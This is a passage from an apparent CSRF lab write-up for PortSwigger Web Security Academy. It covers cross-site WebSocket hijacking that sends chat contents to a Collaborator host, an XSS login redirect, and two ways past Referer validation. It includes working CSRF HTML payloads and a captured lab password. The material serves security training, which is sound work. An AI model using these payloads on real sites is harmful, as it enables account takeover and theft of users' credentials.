2. `ws.onopen` sends `READY` so the chat server starts sending messages.
3. `ws.onmessage` receives each message and sends it to our Collaborator with a POST request.
4. We poll Collaborator and read the chat, which contains the password.

![Lab 9 - the chat is captured](/images/CSRF/CSRF9-2.png)

Click **Poll now**. If we only see a new chat message, we analyze it to get the new subdomain and check its `Access-Control-Allow-Origin` header. That new subdomain also has an XSS in the username field.

![Lab 9 - the sibling domain and its CORS header](/images/CSRF/CSRF9-3.png)

![Lab 9 - XSS confirmed in the username field](/images/CSRF/CSRF9-4.png)

**Exploitation :**

**Payload :**

```javascript
<script>
document.location = "https://cms-subdomain_You_FOuND/login?username=above_websocketURLEncodeVersion&password=fwefwefw";
</script>
```

Put this in the exploit server and **store it first** (***Note: if you only click deliver, it sends the previous payload***), then deliver it to the victim. We can see the username and password in one of the HTTP requests.

![Lab 9 - credentials captured in Collaborator](/images/CSRF/CSRF9-5.png)

```json
{"user":"Hal Pline","content":"No problem carlos, it&apos;s 2es6a7ecf22zzgni7w4l"}
```

Log in with that password. The lab is solved.

### Lab: CSRF where Referer validation depends on header being present

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - there is no CSRF token.

When we change the request method to `GET`, the email changes, so we try the first lab's exploit method. But this time the server replies `Invalid Referer Header`.

![Lab 10 - the Referer header is checked](/images/CSRF/CSRF10-1.png)

***Note: the app checks the `Referer` only when the header is present. If the header is missing, it skips the check. So removing the whole `Referer` header also works.***

**Exploitation :**

Add `<meta name="referrer" content="no-referrer">` to the page. This tells the browser not to send the `Referer` header, so the check is skipped.

**Payload :**

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <meta name="referrer" content="no-referrer">
  <body>
    <form action="https://0aab00f2043ee6d5826c6f7c006a0009.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="damn&#64;ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

Test it in the browser before putting it in the exploit server, like in the first lab. The email changes.

![Lab 10 - the Referer header is suppressed](/images/CSRF/CSRF10-2.png)

Change the email, send it to the exploit server, and deliver it. The lab is solved.

### Lab: CSRF with broken Referer validation

**Goal :** Use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

**Analysis :**

Check the three conditions:

1. **Relevant action** - the email change function.
2. **Cookie-based session** - the app uses a session cookie.
3. **No unpredictable parameter** - there is no CSRF token.

When we change the request method to `GET`, the email changes, so we try the first lab's exploit method. It fails. We then try the previous lab bypass - `<meta name="referrer" content="no-referrer">` - and it also fails.

So we need to find out which part of the `Referer` the app checks.

**How the app checks the Referer (reader explanation) :**

The app does not compare the full `Referer` value. It only checks whether the value **contains** the trusted domain somewhere in the string. That is a broken check, because any URL that includes the domain can pass - even our own exploit URL.

![Lab 11 - the Referer check is a substring match](/images/CSRF/Lab11-1.png)

**Exploitation :**

We make our exploit page URL contain the target domain, and we force the browser to send the full URL as `Referer`.

- `history.pushState('', '', '/?YOUR-LAB-ID.web-security-academy.net')` changes the exploit page's URL so it contains the target domain.
- `<meta name="referrer" content="unsafe-url">` makes the browser send the full URL (including the query string) as `Referer`.
- The app sees the target domain in the `Referer` and accepts the request.

**Payload :**

```html
<html>
 <meta name="referrer" content="unsafe-url">
  <body>
    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacked@ca" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/?YOUR-LAB-ID.web-security-academy.net');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

Also, in the exploit server header, we must put:

```text
Referrer-Policy: unsafe-url
```

Send it to the victim. The lab is solved.
